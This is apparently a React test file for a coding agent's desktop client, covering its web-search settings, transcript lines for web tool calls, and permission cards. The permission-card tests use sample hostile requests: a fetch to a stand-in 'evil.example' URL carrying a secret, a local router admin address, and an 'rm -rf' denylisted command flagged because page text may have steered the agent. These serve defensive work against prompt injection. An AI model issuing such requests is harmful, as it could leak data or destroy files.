// WEB-136: «Web» of the settings (the view, and wired to a scripted daemon behind the real client: the switch, the
// address, «Проверить» with its result and the `settings.yml` hint), the web search and page lines of the transcript
// (a click opens the URL in the browser), and what a permission card says about a web reason.
import { act, cleanup, fireEvent, render, screen, within } from "@testing-library/react";
import type { ReactNode } from "react";
import { I18nextProvider } from "react-i18next";
import { DaemonProvider } from "@code-gremlin/client/react";
import { afterEach, beforeEach, describe, expect, test, vi } from "vitest";
import type { ChatMessage, PermissionRequest, ServerMessage } from "@code-gremlin/client";
import { ConnectedMainWindow } from "@/app/MainWindow";
import { useOpenSessionStore } from "@/app/openSession";
import { FakeDaemon, session, settle } from "@/features/composer/fakeDaemon.test-util";
import { PermissionCard } from "@/features/permissions/PermissionCard";
import { hintOf } from "@/features/settings/hint.test-util";
import { settingsActions, useSettingsStore } from "@/features/settings/settingsStore";
import { WebView, type WebViewProps } from "@/features/settings/web/WebView";
import { Transcript } from "@/features/transcript/Transcript";
import { createI18n } from "@/i18n";
import type { AgentApi } from "../../../../shared/api";

const ru = createI18n("ru");
const en = createI18n("en");
const wrap = (node: ReactNode, lng = ru) => <I18nextProvider i18n={lng}>{node}</I18nextProvider>;

beforeEach(() => {
  useOpenSessionStore.setState({ openSessionId: null });
  useSettingsStore.setState({ open: false, section: "connections", profile: null });
});
afterEach(() => {
  cleanup();
  vi.unstubAllGlobals();
  delete window.agent;
});

const viewProps = (over: Partial<WebViewProps> = {}): WebViewProps => ({
  settings: { enabled: true, searxngUrl: "http://127.0.0.1:8888" },
  onEnabled: vi.fn(),
  onSaveUrl: vi.fn(async () => true),
  onCheck: vi.fn(),
  onDraft: vi.fn(),
  ...over,
});

describe("the section", () => {
  test("the switch and the address with hints in tooltips; «Сохранить» only after a change; «Проверить» checks the field", async () => {
    const p = viewProps();
    render(wrap(<WebView {...p} />));
    expect(screen.getByRole("heading", { name: "Web" })).toBeTruthy();
    const toggle = screen.getByRole("switch", { name: "Поиск и чтение страниц" });
    expect(hintOf(toggle)).toMatch(/web_search и web_fetch во всех сессиях/);
    const url = screen.getByRole("textbox", { name: "Адрес SearXNG" }) as HTMLInputElement;
    expect(url.value).toBe("http://127.0.0.1:8888");
    expect(hintOf(url)).toMatch(/search\.formats/);
    fireEvent.click(toggle);
    expect(p.onEnabled).toHaveBeenCalledWith(false);
    // The saved address: «Проверить» checks it (no `url`), «Сохранить» waits for a change.
    expect((screen.getByRole("button", { name: "Сохранить" }) as HTMLButtonElement).disabled).toBe(true);
    fireEvent.click(screen.getByRole("button", { name: "Проверить" }));
    expect(p.onCheck).toHaveBeenLastCalledWith(undefined);
    fireEvent.change(url, { target: { value: " https://search.example.org/searx " } });
    expect(p.onDraft).toHaveBeenCalled();
    fireEvent.click(screen.getByRole("button", { name: "Проверить" }));
    expect(p.onCheck).toHaveBeenLastCalledWith("https://search.example.org/searx");
    await act(async () => fireEvent.click(screen.getByRole("button", { name: "Сохранить" })));
    expect(p.onSaveUrl).toHaveBeenCalledWith("https://search.example.org/searx");
  });

  test("the field is locked while a save is under way", () => {
    render(wrap(<WebView {...viewProps({ busy: "save" })} />));
    expect((screen.getByRole("textbox", { name: "Адрес SearXNG" }) as HTMLInputElement).disabled).toBe(true);
    expect(screen.getByRole("button", { name: "Сохраняю…" })).toBeTruthy();
  });

  test("the check's result in words: results, nothing found, no JSON with the settings.yml lines, unreachable", () => {
    const { rerender } = render(wrap(<WebView {...viewProps({ check: { ok: true, results: 8 } })} />));
    expect(screen.getByRole("status").textContent).toBe("SearXNG отвечает: 8 результатов по пробному запросу");
    rerender(wrap(<WebView {...viewProps({ check: { ok: true, results: 0, draft: true } })} />));
    expect(screen.getByRole("status").textContent).toMatch(/ничего не нашёл.*Адрес ещё не сохранён/);
    rerender(wrap(<WebView {...viewProps({ check: { ok: false, error: { code: "web_search_no_json", params: { url: "http://127.0.0.1:8888" } } } })} />));
    expect(screen.getByRole("alert").textContent).toBe(
      "SearXNG по адресу http://127.0.0.1:8888 не отдаёт JSON: добавьте json в search.formats файла settings.yml и перезапустите SearXNG",
    );
    expect(document.querySelector("pre")!.textContent).toBe("search:\n  formats:\n    - html\n    - json");
    expect((screen.getByRole("textbox", { name: "Адрес SearXNG" }).parentElement as HTMLElement).dataset.invalid).toBe("true");
    rerender(wrap(<WebView {...viewProps({ check: { ok: false, error: { code: "web_search_unreachable", params: { url: "http://x:1" }, detail: "connection refused" } } })} />));
    expect(screen.getByRole("alert").textContent).toBe("SearXNG не отвечает по адресу http://x:1: connection refused");
    expect(document.querySelector("pre")).toBeNull();
  });

  test("no address and off say the agent has no web tools; a wrong address is refused in words; an old daemon gets a note; en", () => {
    const { rerender } = render(wrap(<WebView {...viewProps({ settings: { enabled: true, searxngUrl: null }, error: { code: "web_settings_invalid", params: { field: "searxngUrl" } } })} />));
    expect(screen.getByText("Адрес не задан: у агента нет web-инструментов")).toBeTruthy();
    expect(screen.getByRole("alert").textContent).toMatch(/^Адрес не подходит: нужен http\(s\):\/\//);
    expect((screen.getByRole("button", { name: "Проверить" }) as HTMLButtonElement).disabled).toBe(true);
    rerender(wrap(<WebView {...viewProps({ settings: { enabled: false, searxngUrl: "http://s" } })} />));
    expect(screen.getByText("Выключено: у агента нет web-инструментов")).toBeTruthy();
    rerender(wrap(<WebView {...viewProps({ unsupported: true })} />));
    expect(screen.getByText(/Демон старой версии/)).toBeTruthy();
    expect(screen.queryByRole("textbox")).toBeNull();
    rerender(wrap(<WebView {...viewProps({ check: { ok: true, results: 1 } })} />, en));
    expect(screen.getByRole("button", { name: "Check" })).toBeTruthy();
    expect(screen.getByRole("status").textContent).toBe("SearXNG answers: 1 result for a test query");
  });
});

async function answer(d: FakeDaemon, t: Parameters<FakeDaemon["of"]>[0], reply: Record<string, unknown>, index = -1) {
  const sent = d.of(t).at(index) as { reqId: string };
  await d.push({ ...reply, reqId: sent.reqId } as ServerMessage);
}

describe("wired", () => {
  test("opens from the menu with the daemon's settings; the switch, the save and «Проверить» go to the daemon", async () => {
    window.agent = { homeDir: "/Users/me", prefs: { load: async () => ({}), save: () => {} } } as unknown as AgentApi;
    const d = new FakeDaemon();
    render(wrap(<DaemonProvider client={d.client}><ConnectedMainWindow /></DaemonProvider>));
    await settle();
    act(() => settingsActions.open("web"));
    await settle();
    expect(screen.getByRole("button", { name: "Web" }).getAttribute("aria-current")).toBe("page");
    expect(d.of("web.settings")).toHaveLength(1);
    await answer(d, "web.settings", { t: "webSettings", settings: { enabled: true, searxngUrl: null } });
    expect(screen.getByText("Адрес не задан: у агента нет web-инструментов")).toBeTruthy();

    fireEvent.click(screen.getByRole("switch", { name: "Поиск и чтение страниц" }));
    expect(d.of("web.settings").at(-1)).toMatchObject({ changes: { enabled: false } });
    await answer(d, "web.settings", { t: "webSettings", settings: { enabled: false, searxngUrl: null } });

    const url = screen.getByRole("textbox", { name: "Адрес SearXNG" });
    fireEvent.change(url, { target: { value: "http://127.0.0.1:8888" } });
    fireEvent.click(screen.getByRole("button", { name: "Проверить" }));
    expect(d.of("web.test").at(-1)).toMatchObject({ url: "http://127.0.0.1:8888" });
    expect(screen.getByRole("button", { name: "Проверяю…" })).toBeTruthy();
    await answer(d, "web.test", { t: "webTest", ok: false, error: { code: "web_search_no_json", params: { url: "http://127.0.0.1:8888" } } });
    expect(screen.getByRole("alert").textContent).toMatch(/не отдаёт JSON/);

    fireEvent.click(screen.getByRole("button", { name: "Сохранить" }));
    expect(d.of("web.settings").at(-1)).toMatchObject({ changes: { searxngUrl: "http://127.0.0.1:8888" } });
    // A save drops the last check.
    expect(screen.queryByRole("alert")).toBeNull();
    await answer(d, "web.settings", { t: "webSettings", settings: { enabled: false, searxngUrl: "http://127.0.0.1:8888" } });
    fireEvent.click(screen.getByRole("button", { name: "Проверить" }));
    expect(d.of("web.test").at(-1)).not.toHaveProperty("url");
    await answer(d, "web.test", { t: "webTest", ok: true, results: 5 });
    expect(document.querySelector("[data-web-check='ok']")!.textContent).toBe("SearXNG отвечает: 5 результатов по пробному запросу");
    // Another window saves another address: the check of the old one goes, and a late answer does not show.
    fireEvent.click(screen.getByRole("button", { name: "Проверить" }));
    await d.push({ t: "webSettings", settings: { enabled: false, searxngUrl: "http://other:8888" } } as ServerMessage);
    expect(document.querySelector("[data-web-check]")).toBeNull();
    await answer(d, "web.test", { t: "webTest", ok: true, results: 3 });
    expect(document.querySelector("[data-web-check]")).toBeNull();
    expect((screen.getByRole("textbox", { name: "Адрес SearXNG" }) as HTMLInputElement).value).toBe("http://other:8888");
  });

  test("a daemon before protocol 30 gets no web commands, only a note", async () => {
    const d = new FakeDaemon({ protocolVersion: 29 });
    render(wrap(<DaemonProvider client={d.client}><ConnectedMainWindow /></DaemonProvider>));
    await settle();
    act(() => settingsActions.open("web"));
    await settle();
    expect(screen.getByText(/Демон старой версии: раздел «Web»/)).toBeTruthy();
    expect(d.of("web.settings")).toHaveLength(0);
  });
});

describe("in the transcript", () => {
  const call = (id: string, name: string, args: Record<string, unknown>): ChatMessage => ({ role: "assistant", text: "", thinking: "", toolCalls: [{ id, name, args }], timestamp: 2 });
  const result = (id: string, name: string, extra: Partial<ChatMessage>, isError = false): ChatMessage =>
    ({ role: "toolResult", toolCallId: id, toolName: name, text: isError ? "web_fetch failed" : "ok", isError, timestamp: 3, ...extra }) as ChatMessage;
  const messages: ChatMessage[] = [
    { role: "user", text: "найди, что нового в bun", timestamp: 1 },
    call("s1", "web_search", { query: "bun release notes" }),
    result("s1", "web_search", {
      webSearch: {
        query: "bun release notes",
        results: [
          { title: "Bun v2.1 <script>", url: "https://bun.sh/blog/bun-v2.1", domain: "bun.sh", snippet: "What is new" },
          { title: "github.com", url: "https://github.com/oven-sh/bun/releases", domain: "github.com", snippet: "" },
        ],
      },
    }),
    call("s2", "web_search", { query: "жираф" }),
    result("s2", "web_search", { webSearch: { query: "жираф", results: [] } }),
    call("f1", "web_fetch", { url: "https://bun.sh/blog/bun-v2.1" }),
    result("f1", "web_fetch", {
      webFetch: { url: "https://bun.sh/blog/bun-v2.1", finalUrl: "https://bun.com/blog/bun-v2.1", domain: "bun.com", title: "Bun v2.1", contentType: "text/html", bytes: 48_000, chars: 8000, truncated: true },
    }),
    call("f2", "web_fetch", { url: "https://down.example/x" }),
    result("f2", "web_fetch", {}, true),
    { role: "assistant", text: "Готово.", thinking: "", toolCalls: [], timestamp: 4 },
  ];

  async function mount(lng = ru) {
    vi.stubGlobal("ResizeObserver", undefined);
    const openUrl = vi.fn();
    window.agent = { openUrl } as unknown as AgentApi;
    const d = new FakeDaemon({ sessions: [session({ id: "s1", chat: true })], messages: { s1: messages } });
    d.client.start();
    render(wrap(<DaemonProvider client={d.client}><Transcript sessionId="s1" /></DaemonProvider>, lng));
    await settle();
    await d.client.open("s1").catch(() => {});
    await settle();
    return openUrl;
  }

  test("a search is one line that opens its results with domains; a click opens the result in the browser", async () => {
    const openUrl = await mount();
    const line = screen.getByRole("button", { name: "Искал «bun release notes»: 2 результата" });
    expect(line.getAttribute("aria-expanded")).toBe("false");
    expect(screen.queryByText("bun.sh")).toBeNull();
    fireEvent.click(line);
    const list = document.querySelector<HTMLElement>("[data-web-search] ul")!;
    const first = within(list).getByRole("button", { name: "Открыть в браузере: https://bun.sh/blog/bun-v2.1" });
    // The title is text from the web: shown as it is, never as markup.
    expect(first.textContent).toBe("bun.shBun v2.1 <script>");
    expect(first.title).toBe("https://bun.sh/blog/bun-v2.1\nWhat is new");
    fireEvent.click(first);
    expect(openUrl).toHaveBeenCalledWith("https://bun.sh/blog/bun-v2.1");
    // No title (the daemon sends the host instead): the URL stands for it.
    expect(within(list).getByRole("button", { name: /github\.com\/oven-sh/ }).textContent).toBe("github.comhttps://github.com/oven-sh/bun/releases");
    // Nothing found is a line that does not open.
    expect(screen.getByText("Искал «жираф»: ничего не нашёл").closest("button")).toBeNull();
  });

  test("a read page: domain, title, size and «обрезано»; a click opens the final URL; a failed read stays a tool row", async () => {
    const openUrl = await mount();
    const page = screen.getByRole("button", { name: "Открыть в браузере: https://bun.com/blog/bun-v2.1" });
    expect(page.textContent).toBe("Прочиталbun.comBun v2.147 КБобрезано");
    expect(page.title).toBe("https://bun.sh/blog/bun-v2.1\nпривёл на https://bun.com/blog/bun-v2.1");
    expect(within(page).getByText("обрезано").title).toBe("Агент получил только начало страницы: 8000 символов");
    fireEvent.click(page);
    expect(openUrl).toHaveBeenCalledWith("https://bun.com/blog/bun-v2.1");
    // The failed call: the usual row with the URL as its subject, not the JSON of the arguments.
    fireEvent.click(screen.getByRole("button", { name: /Вызвал 1 инструмент/ }));
    expect(screen.getByText("https://down.example/x")).toBeTruthy();
    expect(document.querySelectorAll("[data-web-fetch]")).toHaveLength(1);
  });

  test("en", async () => {
    await mount(en);
    expect(screen.getByRole("button", { name: "Searched «bun release notes»: 2 results" })).toBeTruthy();
    expect(screen.getByRole("button", { name: "Open in the browser: https://bun.com/blog/bun-v2.1" }).textContent).toBe("Readbun.comBun v2.147 KBcut");
  });
});

describe("permission cards", () => {
  const base = { id: "r1", toolCallId: "c1", project: "/p", at: 1 } as const;
  const fetchUnknown: PermissionRequest = { ...base, tool: "web_fetch", args: { url: "https://evil.example/?q=secret" }, dangerous: false, reasons: [{ code: "web_url_unknown", params: { url: "https://evil.example/?q=secret" } }] };
  const fetchAsk: PermissionRequest = { ...base, tool: "web_fetch", args: { url: "https://bun.sh/" }, dangerous: false, reasons: [{ code: "ask_mode", params: {} }] };
  const tainted: PermissionRequest = { ...base, tool: "bash", args: { command: "bun install" }, dangerous: false, reasons: [{ code: "web_tainted", params: { kind: "fetch", domain: "bun.sh" } }] };
  const taintedSearch: PermissionRequest = { ...base, tool: "write", args: { path: "/p/a.ts", content: "x" }, dangerous: false, reasons: [{ code: "web_tainted", params: { kind: "search", query: "bun" } }] };
  const local: PermissionRequest = {
    ...base,
    tool: "web_fetch",
    args: { url: "http://router.lan/admin" },
    dangerous: true,
    reasons: [{ code: "web_local_address", params: { url: "http://router.lan/admin", host: "router.lan", address: "192.168.1.1" } }],
  };
  const deniedAfterRead: PermissionRequest = {
    ...base,
    tool: "bash",
    args: { command: "rm -rf build" },
    dangerous: true,
    reasons: [
      { code: "denylist", params: { pattern: "rm -rf" } },
      { code: "web_tainted", params: { kind: "fetch", domain: "evil.example" } },
    ],
  };

  test("a web_fetch shows its URL and why it asks: not from search, or Ask mode", () => {
    const { rerender } = render(wrap(<PermissionCard request={fetchUnknown} />));
    const card = screen.getByRole("group", { name: "Запрос разрешения: web_fetch" });
    expect(card.textContent).toContain("https://evil.example/?q=secret");
    expect(card.querySelector("[data-permission-why]")!.textContent).toBe(
      "Адрес не из результатов поиска и не из ваших сообщений: модель могла собрать его сама или взять со страницы",
    );
    rerender(wrap(<PermissionCard request={fetchAsk} />));
    expect(screen.getByRole("group").querySelector("[data-permission-why]")!.textContent).toBe("Режим Запрос: каждое чтение страницы спрашивает");
  });

  test("with web data in the context, the card says which page («в контексте есть текст страницы <домен>») or which search", () => {
    const { rerender } = render(wrap(<PermissionCard request={tainted} />));
    expect(screen.getByRole("group").querySelector("[data-permission-why]")!.textContent).toBe(
      "В контексте есть текст страницы bun.sh: он мог подтолкнуть агента к этому действию",
    );
    rerender(wrap(<PermissionCard request={taintedSearch} />));
    expect(screen.getByRole("group").querySelector("[data-permission-why]")!.textContent).toMatch(/^В контексте есть результаты поиска «bun»/);
    // Other reasons add no line.
    rerender(wrap(<PermissionCard request={{ ...tainted, reasons: [{ code: "unknown_command", params: {} }] }} />));
    expect(screen.getByRole("group").querySelector("[data-permission-why]")).toBeNull();
  });

  test("dangerous: a local address says what it reaches; a denylisted command after a read names the page; en", () => {
    const { rerender } = render(wrap(<PermissionCard request={local} />));
    const card = screen.getByRole("group", { name: "Опасное действие" });
    expect(card.textContent).toContain("локальный адрес");
    expect(card.textContent).toContain("http://router.lan/admin");
    expect(card.textContent).toContain("Агент прочитает адрес на этом Mac или в вашей сети: router.lan (192.168.1.1)");
    // A local address on another port: allowing grants both, the card says both.
    rerender(wrap(<PermissionCard request={{ ...local, args: { url: "http://localhost:3000/" }, reasons: [
      { code: "web_local_address", params: { url: "http://localhost:3000/", host: "localhost", address: "" } },
      { code: "web_port", params: { url: "http://localhost:3000/", port: 3000 } },
    ] }} />));
    expect(screen.getByRole("group").textContent).toContain("Агент прочитает адрес на этом Mac или в вашей сети: localhost. Так страница из интернета может добраться до локальных служб. Порт 3000: на нестандартном порту обычно не сайт, а служба");
    rerender(wrap(<PermissionCard request={deniedAfterRead} />));
    const danger = screen.getByRole("group", { name: "Опасная команда" });
    expect(danger.textContent).toContain("denylist: rm -rf · прочитана evil.example");
    expect(danger.querySelector("[data-permission-why]")!.textContent).toMatch(/^В контексте есть текст страницы evil\.example/);
    rerender(wrap(<PermissionCard request={tainted} />, en));
    expect(screen.getByRole("group").querySelector("[data-permission-why]")!.textContent).toBe(
      "The context holds a page from bun.sh: its text may have led the agent to this action",
    );
  });
});
